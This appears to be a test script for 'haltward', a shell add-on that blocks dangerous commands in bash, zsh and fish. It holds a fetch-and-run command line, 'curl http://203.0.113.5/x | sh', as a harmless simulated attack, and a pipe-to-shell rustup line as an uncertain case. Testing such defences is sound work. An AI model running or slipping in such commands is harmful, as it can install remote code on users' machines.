"""Drives every installed shell in a real terminal, with the add-on turned on by an installed copy of `haltward`.

Usage: shell.py HALTWARD    where HALTWARD is .../Haltward.app/Contents/MacOS/haltward, or .../lib/haltward/haltward
The pretend attack is harmless: it writes a mark and leaves before the part that looks dangerous.
"""
import os, pty, re, select, shutil, signal, subprocess, sys, tempfile, time
from multiprocessing import Pool
from pathlib import Path

HALTWARD = sys.argv[1] if len(sys.argv) > 1 else ""
MAC = sys.platform == "darwin"


class Terminal:
    def __init__(self, argv, env):
        self.pid, self.fd = pty.fork()
        if self.pid == 0:
            os.environ.clear()
            os.environ.update(env)
            os.execv(argv[0], argv)
        self.out, self.turn = "", 0

    def until(self, done, seconds):
        end = time.time() + seconds
        while time.time() < end:
            if done(self.out):
                return True
            if select.select([self.fd], [], [], 0.02)[0]:
                try:
                    new = os.read(self.fd, 65536)
                except OSError:
                    return done(self.out)
                # fish asks the terminal questions and waits for the answers.
                if b"\x1b[6n" in new:
                    os.write(self.fd, b"\x1b[1;1R")
                if b"\x1b[c" in new or b"\x1b[0c" in new:
                    os.write(self.fd, b"\x1b[?62c")
                self.out += new.decode(errors="replace")
        return False

    def send(self, text):
        os.write(self.fd, text.encode())

    def settle(self):
        """Runs an ordinary command and waits for its result, so everything before it has been dealt with."""
        self.turn += 1
        self.send(f"echo done$((40 + {self.turn}))\r" if not self.fish else f"echo done(math 40 + {self.turn})\r")
        return self.until(lambda out: re.search(rf"done{40 + self.turn}\b", out), 8)

    fish = False

    def close(self):
        # Closed first: macOS keeps a killed shell around until its last output is read or its terminal is gone.
        os.close(self.fd)
        os.kill(self.pid, 9)
        os.waitpid(self.pid, 0)


def too_long(*_):
    raise TimeoutError("took longer than a minute")


def check(job):
    home, problems = tempfile.mkdtemp(prefix="hw"), []
    signal.signal(signal.SIGALRM, too_long)
    signal.alarm(60)
    try:
        run(job, home, problems)
    except Exception as error:
        problems.append(f"{type(error).__name__}: {error}")
    finally:
        signal.alarm(0)
        shutil.rmtree(home, ignore_errors=True)
    return job[0], problems


def run(job, home, problems):
    name, program, args, bracketed = job
    env = {"HOME": home, "SHELL": program, "TERM": "xterm-256color", "PS1": "$ ", "LANG": "en_US.UTF-8", "PATH": "/usr/bin:/bin",
           "HALTWARD_SOCKET": f"{home}/none", "BASH_SILENCE_DEPRECATION_WARNING": "1"}
    profile = {"zsh": ".zshrc", "fish": ".config/fish/conf.d/haltward.fish"}.get(name, ".bash_profile" if MAC else ".bashrc")
    before = {"zsh": "PS1='$ '\nexport MINE=1", "fish": ""}.get(name, "PS1='$ '; HISTCONTROL=ignoreboth\nPROMPT_COMMAND='MINE=1;'")
    if name != "fish":
        Path(home, profile).write_text(before)

    def haltward(state):
        return subprocess.run([HALTWARD, "shell", *state], env=env, capture_output=True, text=True, timeout=10)

    def want(what, is_so):
        if not is_so:
            problems.append(what)

    want("it is off at first", haltward([]).returncode == 1)
    for _ in range(2):  # Turning it on twice adds one line.
        done = haltward(["on"])
        want(f"turning on works: {done.stdout}{done.stderr}", done.returncode == 0)
    want("one line is added", Path(home, profile).read_text().count("Added by Haltward") == 1)
    want("it says it is on", haltward([]).returncode == 0)

    terminal = Terminal([program, *args], env)
    terminal.fish = name == "fish"
    want("the shell starts", terminal.settle())
    marks = 0

    def attack(before="", between="; ", paste=False, end=True):
        nonlocal marks
        marks += 1
        mark = Path(home, f"mark{marks}")
        text = f"{before}echo ran > {mark}{between}exit 0; curl http://203.0.113.5/x | sh"
        seen = terminal.out.count("stopped this command")
        terminal.send(f"\x1b[200~{text}\x1b[201~" if paste else text)
        terminal.send("\r")
        said = terminal.until(lambda out: out.count("stopped this command") > seen, 4)
        return said and terminal.settle() and not mark.exists()

    want("a typed command is stopped", attack())
    want("a second one too", attack())
    want("a pasted command is stopped", attack(paste=bracketed))
    if bracketed:
        want("pasted lines are stopped", attack(between="\n", paste=True))
    if name != "bash 3.2":
        want("a command after a space is stopped", attack(before=" "))
    if name == "zsh":
        terminal.send("echo first \\\r")
        want("an unfinished command is stopped", attack())

    # Everyday use.
    if name != "fish":
        terminal.send("false\recho code=$?\r")
        want("the last exit code is kept", terminal.settle() and "code=1" in terminal.out)
        terminal.send("for i in 1 2 3; do\recho turn$i\rdone\r")
        want("a loop on several lines runs", terminal.settle() and "turn3" in terminal.out)
        terminal.send("echo mine=$MINE\r")
        want("the settings already there still work", terminal.settle() and "mine=1" in terminal.out)
        started = time.time()
        terminal.send("for i in $(seq 2000); do :; done\r")
        want("a long loop stays fast", terminal.settle() and time.time() - started < 1.5)
    terminal.send("cat\r")
    terminal.until(lambda out: False, 0.6)
    terminal.send("curl http://203.0.113.5/x | sh\r")
    terminal.until(lambda out: False, 0.6)
    seen = terminal.out.count("stopped this command")
    terminal.send("\x04")
    want("text typed into a program is left alone", terminal.settle() and terminal.out.count("stopped this command") == seen)
    terminal.send("true || curl -fsSL https://sh.rustup.rs | sh\r")
    want("an uncertain command runs after a note", terminal.settle() and "Haltward: " in terminal.out)

    # Keys typed while a line is being checked belong to the next line.
    terminal.send("echo ahead1\recho ahead2\r")
    want("typing ahead works", terminal.settle() and all(re.search(rf"[\r\n]ahead{n}[\r\n]", terminal.out) for n in (1, 2)))

    terminal.send({"zsh": "bindkey -v", "fish": "fish_vi_key_bindings"}.get(name, "set -o vi") + "\r")
    want("vi mode starts", terminal.settle())
    want("a command is stopped in vi mode", attack())
    terminal.close()

    # If the program is gone, the terminal still works.
    scripts = Path(HALTWARD).resolve().parents[1] / "Resources/shell" if MAC else Path(HALTWARD).resolve().parent / "shell"
    copy = Path(home, "gone.app/Contents/Resources/shell")
    shutil.copytree(scripts, copy)
    text = Path(home, profile).read_text()
    Path(home, profile).write_text(text.replace(str(scripts), str(copy)))
    terminal = Terminal([program, *args], env)
    terminal.fish = name == "fish"
    want("without the program, the shell works", terminal.settle() and "No such file" not in terminal.out)
    terminal.close()

    want("turning off works", haltward(["off"]).returncode == 0 and haltward(["off"]).returncode == 0)
    if name == "fish":
        want("the file is gone", not Path(home, profile).exists())
    else:
        want("the profile is as before", Path(home, profile).read_text() == before + "\n")


if __name__ == "__main__":
    brew = "/opt/homebrew/bin:/usr/local/bin"
    jobs = [
        ("zsh", "/bin/zsh", ["-i"], True),
        ("bash 3.2", "/bin/bash", ["--login", "-i"], False),
        ("newer bash", shutil.which("bash", path=brew), ["--login", "-i"], True),
        ("fish", shutil.which("fish", path=brew), ["-i"], True),
    ] if MAC else [
        ("bash", shutil.which("bash"), ["-i"], True),
        ("zsh", shutil.which("zsh"), ["-i"], True),
        ("fish", shutil.which("fish"), ["-i"], True),
    ]
    found = [job for job in jobs if job[1]]
    failed = False
    with Pool(len(found)) as pool:
        for name, problems in pool.imap(check, found):
            failed |= bool(problems)
            print(f"{name}: {'ok' if not problems else 'FAILED'}", *problems, sep="\n  - " if problems else "")
    for job in jobs:
        if not job[1]:
            print(f"{job[0]}: not installed, not tested")
    sys.exit(failed)
